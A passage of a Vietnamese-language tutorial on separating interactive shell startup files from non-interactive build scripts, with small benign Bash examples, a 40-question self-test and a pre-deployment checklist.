HOME của người phát triển
  .bash_profile       # Điều phối login session
  .bashrc             # Prompt, alias, completion interactive

project/
  scripts/
    build.sh          # Entrypoint non-interactive có contract
    lib/
      common.sh       # API code đáng tin; không tự nạp ở mọi shell
  config/
    app.json          # Dữ liệu cấu hình, không phải shell code
  README (nếu có)     # Tài liệu lệnh chạy và biến đầu vào
```

Các tên file ở đây là **kiến trúc gợi ý**, không yêu cầu tạo file ngoài những file được giao trong bước soạn tài liệu.

### 26.1. Login profile điều phối UI, không chạy build

```bash
# ~/.bash_profile — đoạn minh họa:
case $- in
  *i*)
    if [ -r "$HOME/.bashrc" ]; then
      . "$HOME/.bashrc"
    fi
    ;;
esac
```

File này không trực tiếp chạy `build.sh`, `git status` hay một quy trình deploy. Nếu cần thiết lập login environment chung, hãy quản lý tại lớp môi trường thích hợp và tránh lặp vô hạn giữa `.bash_profile` và `.bashrc`.

### 26.2. Rc file chỉ chứa hành vi dành cho người dùng

```bash
# ~/.bashrc — đoạn minh họa:
case $- in
  *i*) ;;
  *) return ;;
esac

PS1='\u@\h:\w\$ '
alias ll='ls -l'
```

Chú ý `return` chỉ phù hợp khi file được source (như khi Bash xử lý rc). Không chạy `~/.bashrc` như một chương trình độc lập và không để nó xuất banner trước guard.

### 26.3. Entrypoint tự xác thực input

```bash
#!/usr/bin/env bash

set -euo pipefail

app_env=${APP_ENV:-dev}

case "$app_env" in
  dev|test|prod) ;;
  *)
    printf 'ERROR: unsupported APP_ENV\n' >&2
    exit 2
    ;;
esac

if ! command -v git >/dev/null 2>&1; then
  printf 'ERROR: git not found\n' >&2
  exit 127
fi

# Minh họa dữ liệu output: không có prompt/banner.
printf 'APP_ENV=%s\n' "$app_env"
```

Script này **không** lấy cấu hình từ alias, interactive prompt hay file profile. Nếu output cần JSON, phải dùng encoder phù hợp cho dữ liệu tùy ý, không chỉ ghép chuỗi không escape. Trong ví dụ `APP_ENV` được giới hạn vào ba giá trị nên output đơn giản có thể kiểm tra được.

### 26.4. Invocation trong terminal và CI theo cùng hợp đồng

```bash
# Cùng kiểu gọi từ terminal hoặc CI:
APP_ENV=test bash ./scripts/build.sh
```

Nó vẫn có thể chạy khác nếu executable trong PATH, quyền file hoặc version công cụ khác nhau. Vì vậy kiến trúc tốt còn cần **pin dependency/runtime**, kiểm thử trên runner và ghi các yêu cầu hỗ trợ trong tài liệu.

### 26.5. Khi UI và script cần chung một giá trị

Giả sử cả prompt và script cần tên môi trường `dev/test/prod`. Thay vì để script `source ~/.bashrc`, hãy:

1. Chọn **nguồn dữ liệu được quản lý**, ví dụ biến environment được launcher/CI cấp hoặc file config có parser.
2. Định nghĩa tên, kiểu, tập giá trị và quyền truy cập.
3. Để **prompt đọc giá trị đó chỉ nhằm hiển thị**, có fallback khi thiếu.
4. Để **script validate lại** tại lúc chạy, không coi nhãn prompt là bằng chứng.
5. Không dùng `eval`/`source` file dữ liệu chưa tin cậy.
6. Không hiển thị secret, ngay cả khi cả prompt và script đều cần một phần context.

**Kiến trúc này giữ một nguồn dữ liệu nhưng tách trách nhiệm:** UI hiển thị, script thực thi, runtime quản lý dependency và secret.

## 27. Câu hỏi tự kiểm tra

1. **Vì sao không để CI phụ thuộc `~/.bashrc`?** Vì rc thường phục vụ interactive UI, có side effects và không được mọi runner đọc.
2. **Interactive và login có đồng nghĩa không?** Không; chúng là các trục riêng.
3. **Có TTY có chứng minh shell interactive không?** Không; file descriptor và chế độ shell là hai phép đo riêng.
4. **Bash interactive non-login thường đọc file nào?** `~/.bashrc` theo quy tắc Bash thông thường.
5. **Bash login thường đọc tất cả ba user login file không?** Không; thường chọn file đầu tiên phù hợp theo thứ tự ưu tiên.
6. **`~/.bash_profile` luôn tự nạp `~/.bashrc` không?** Không; phải có logic explicit source hoặc cấu hình tương đương.
7. **Non-interactive Bash luôn không đọc file nào không?** Không; có cơ chế `BASH_ENV` và một số nhánh đặc biệt.
8. **`BASH_ENV` có tìm file bằng PATH không?** Không; giá trị mở rộng được dùng làm tên file theo cơ chế Bash.
9. **Tại sao `BASH_ENV` nhạy cảm bảo mật?** Có thể khiến Bash con thực thi mã trước script.
10. **SSH remote command có luôn không đọc `~/.bashrc` không?** Không; có các trường hợp đặc biệt theo cách shell được gọi.
11. **Guard interactive Bash thường dựa vào đâu?** Dấu `i` trong `$-`.
12. **Vì sao đặt guard trước banner?** Vì banner có thể đã làm bẩn stdout trước khi guard chạy.
13. **`return` ở top-level file rc có luôn dùng được khi chạy như script không?** Không; phù hợp khi file đang được source.
14. **Biến chưa export có tự đi vào Bash con không?** Thông thường không.
15. **Alias của terminal có phải API ổn định cho script không?** Không.
16. **`source script.sh` và `bash script.sh` có giống scope không?** Không; source chạy trong caller, bash script chạy trong process con.
17. **Vì sao script cần xác định working directory?** Vì relative path phụ thuộc PWD khi process chạy.
18. **`BASH_SOURCE` có phải POSIX `sh` không?** Không; là Bash-specific.
19. **Cách chọn executable ổn định hơn alias?** Dùng đường dẫn rõ hoặc PATH được quản lý và kiểm tra version.
20. **Thay PATH bằng một chuỗi hardcode có portable không?** Không; phụ thuộc nền tảng/runtime.
21. **Vì sao cần kiểm tra locale?** Sort, encoding và character classes có thể thay đổi theo locale.
22. **`umask` trong entrypoint có ảnh hưởng file được tạo không?** Có.
23. **`set -e` có bắt mọi lỗi trong Bash không?** Không; có nhiều ngoại lệ theo ngữ cảnh.
24. **Đặt `set -euo pipefail` trong rc chung có nên không?** Không nên khi nó đổi behavior của caller ngoài hợp đồng.
25. **Vì sao stdout phải sạch?** Downstream có thể parse JSON, CSV hoặc giao thức cụ thể.
26. **PowerShell `-NoProfile` có xóa environment từ parent không?** Không.
27. **`$PSScriptRoot` khác `Get-Location` ở đâu?** Vị trí script so với location hiện hành.
28. **PowerShell dot sourcing có ảnh hưởng caller không?** Có thể, vì chạy trong scope hiện tại.
29. **`ENV` POSIX có đồng nhất `BASH_ENV` không?** Không; cơ chế và tình huống áp dụng khác.
30. **Vì sao `.zshenv` của Zsh nên tối giản?** Nó có thể được đọc cả khi Zsh không tương tác.
31. **Fish thường dùng cách nào kiểm tra interactive?** `status is-interactive`.
32. **CMD `/D` và PowerShell `-NoProfile` có giống hoàn toàn không?** Không; nhắm cơ chế startup riêng.
33. **systemd `EnvironmentFile` có phải file script shell để source không?** Không.
34. **Cron có tự nhận PATH của terminal không?** Không thể giả định.
35. **Docker entrypoint có tự chạy login profile không?** Không phải hành vi mặc định chung.
36. **`env -i` có sandbox filesystem không?** Không.
37. **Script nhận config từ người khác có nên `eval` không?** Không; dùng parser và validate.
38. **Nguồn secret phù hợp cho CI là gì?** Cơ chế quản lý secret/credential được phê duyệt của nền tảng.
39. **Một công cụ chỉ chạy được sau khi mở terminal nói lên điều gì?** Có thể nó đang phụ thuộc startup environment/alias/profile cá nhân.
40. **Nguyên tắc phân tách cuối cùng?** UI config cho con người; script config là hợp đồng runtime độc lập và có thể kiểm thử.

## 28. Checklist trước khi đưa startup config và script vào vận hành

### 28.1. Phân tách đúng trách nhiệm

- [ ] Đã xác định chính xác shell/interpreter và phiên bản runtime đích?
- [ ] Đã phân biệt interactive, login, non-login và TTY thay vì coi chúng là một?
- [ ] Đã xác định startup files nào có thể được shell nạp trong từng mode?
- [ ] `~/.bashrc`/`.zshrc`/Fish UI config chỉ chứa hành vi dành cho tương tác?
- [ ] Interactive guard được đặt trước banner, prompt, network hoặc lệnh có side effect?
- [ ] Login profile không vô tình source rc file ở mode không phù hợp?
- [ ] Profile và rc file không tự source lẫn nhau thành vòng lặp?
- [ ] Không để một plugin prompt/theme làm thay logic build hoặc deploy?
- [ ] Alias, completion và keybindings không phải dependency của automation?
- [ ] Entrypoint được gọi như chương trình, không bị source ngoài hợp đồng?
- [ ] Thư viện được source có mã đáng tin và hợp đồng side effects rõ ràng?

### 28.2. Cấu hình và dependency của script

- [ ] Script có shebang/interpreter đúng thay vì dựa vào login shell của user?
- [ ] Cấu hình input đã được nêu tên, kiểu, giá trị hợp lệ và thứ tự ưu tiên?
- [ ] Các tham số bắt buộc được validate trước khi tạo file hoặc gọi network?
- [ ] File dữ liệu được parse theo định dạng, không `eval`/`source` nội dung không tin cậy?
- [ ] Các executable được xác định bằng PATH được quản lý hoặc đường dẫn rõ?
- [ ] Đã kiểm tra executable/version và quyền thư mục PATH của runner thật?
- [ ] Đã tránh đưa thư mục writable bởi user lạ lên đầu PATH?
- [ ] Đã xem xét `BASH_ENV`, `ENV` và environment do parent cấp?
- [ ] Đã không dùng `bash -i` hoặc nạp rc cá nhân chỉ để “sửa PATH” của CI?
- [ ] Script không giả định PWD là thư mục chứa script?
- [ ] Đã kiểm soát locale, timezone, umask và HOME khi chúng ảnh hưởng output?
- [ ] Đã định nghĩa rõ mức dùng `set -e`, `nounset`, `pipefail` và cách bắt lỗi?

### 28.3. Output, quyền và bí mật

- [ ] Stdout chứa đúng dữ liệu theo contract; không lẫn banner hay escape màu?
- [ ] Stderr chỉ chứa chẩn đoán thích hợp, không in credential hoặc toàn bộ environment?
- [ ] Exit status giúp caller phân biệt thành công và lỗi đầu vào/dependency?
- [ ] Script không hỏi người dùng qua terminal nếu job yêu cầu non-interactive?
- [ ] Các file tạm/output có quyền và đường dẫn được kiểm soát?
- [ ] Secret được cấp qua cơ chế được ủy quyền, không hardcode vào dotfile/repo?
- [ ] Startup file, thư viện và các thư mục chứa chúng có ownership/quyền phù hợp?
- [ ] Không tải rồi thực thi plugin/installer chưa được xác minh trong startup?
- [ ] Không tăng quyền bằng `sudo`/Administrator chỉ để giải quyết lỗi config?

### 28.4. Kiểm thử và quản lý thay đổi

- [ ] Đã thử Bash interactive/non-interactive/login theo môi trường hỗ trợ?
- [ ] Đã thử ít nhất một lần khi không nạp profile cá nhân?
- [ ] Đã thử script với PWD khác thư mục source và đường dẫn có khoảng trắng?
- [ ] Đã thử các trường hợp thiếu biến, thiếu binary, config sai và file không đọc được?
- [ ] Đã thử PowerShell với `-NoProfile` nếu ứng dụng hỗ trợ Windows/PowerShell?
- [ ] Đã kiểm tra Zsh `.zshenv` và Fish config khi triển khai các shell này?
- [ ] Đã thử cron/systemd/container/CI runner hoặc SSH mode mà hệ thật sử dụng?
- [ ] Đã kiểm tra stdout/stderr tách biệt và mã thoát trong tình huống lỗi?
- [ ] Đã so sánh behavior trên môi trường sạch với terminal phát triển?
- [ ] Đã ghi lại nguồn cấu hình và version toolchain để người khác tái tạo?
- [ ] Đã có kế hoạch rollback khi sửa startup config của nhóm?
- [ ] Đã giữ thay đổi đúng phạm vi quyền của mình, không sửa dotfile/system config của người khác?

**Ghi nhớ:** Cấu hình khởi động dành cho **người sử dụng terminal** và cấu hình dành cho **script tự động** không có cùng mục đích. Bash login profile, `~/.bashrc`, `BASH_ENV`, PowerShell profile, Zsh `.zshenv`, Fish config và CMD AutoRun được nạp theo những quy tắc khác nhau. Đừng biến sự khác biệt ấy thành một dependency vô hình. Hãy để prompt/alias/completion ở lớp **interactive**, còn script tự khai báo interpreter, dependency, biến đầu vào, đường dẫn, lỗi và output. Khi script chạy được trong môi trường non-interactive được kiểm soát và không cần “mở terminal đúng cách trước”, bạn đã tiến gần tới tự động hóa **an toàn, lặp lại được và dễ kiểm tra**.
